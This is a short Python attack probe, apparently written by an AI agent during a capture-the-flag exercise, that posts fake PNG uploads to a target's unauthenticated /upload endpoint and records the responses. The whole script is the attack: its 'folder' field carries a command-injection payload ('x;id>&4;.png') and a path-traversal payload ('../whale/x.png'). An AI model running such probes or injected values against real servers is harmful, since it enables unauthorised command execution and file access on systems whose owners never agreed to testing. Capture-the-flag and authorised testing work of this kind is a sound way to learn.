#!/usr/bin/env python3
import argparse
import json
import os
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar


def multipart(fields, files):
    boundary = "----codexprobe" + os.urandom(8).hex()
    chunks = []
    for name, value in fields.items():
        chunks.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{value}\r\n".encode())
    for name, (filename, content, ctype) in files.items():
        chunks.append(
            f"--{boundary}\r\nContent-Disposition: form-data; name=\"{name}\"; filename=\"{filename}\"\r\nContent-Type: {ctype}\r\n\r\n".encode()
            + content
            + b"\r\n"
        )
    chunks.append(f"--{boundary}--\r\n".encode())
    return boundary, b"".join(chunks)


def request(base, path, method="GET", data=None, headers=None):
    url = urllib.parse.urljoin(base, path)
    cj = CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPRedirectHandler())
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(req, timeout=12) as r:
            raw = r.read()
            return {"status": r.status, "url": r.geturl(), "headers": dict(r.headers.items()), "body": raw[:20000].decode("utf-8", "replace"), "cookies": [c.name + "=" + c.value for c in cj]}
    except urllib.error.HTTPError as e:
        raw = e.read()
        return {"status": e.code, "url": url, "headers": dict(e.headers.items()), "body": raw[:20000].decode("utf-8", "replace"), "cookies": [c.name + "=" + c.value for c in cj]}
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e), "url": url, "cookies": [c.name + "=" + c.value for c in cj]}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", default="live_upload_unauth_probe.json")
    args = ap.parse_args()
    base = args.base if args.base.endswith("/") else args.base + "/"
    probes = []
    for folder in ["plain.png", "x;id>&4;.png", "../whale/x.png"]:
        boundary, body = multipart({"folder": folder}, {"file": ("tiny.png", b"\x89PNG\r\n\x1a\nprobe", "image/png")})
        headers = {"Content-Type": f"multipart/form-data; boundary={boundary}", "User-Agent": "codex-ctf-upload-unauth/1.0"}
        res = request(base, "upload", "POST", body, headers)
        probes.append({"folder": folder, "result": res})
        print("POST /upload", folder, "->", res.get("status", res.get("error")), "final", res.get("url"), "set-cookie", res.get("headers", {}).get("Set-Cookie"), "body", res.get("body", "")[:120].replace("\n", " "))
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump({"base": base, "probes": probes}, f, indent=2, sort_keys=True)


if __name__ == "__main__":
    main()
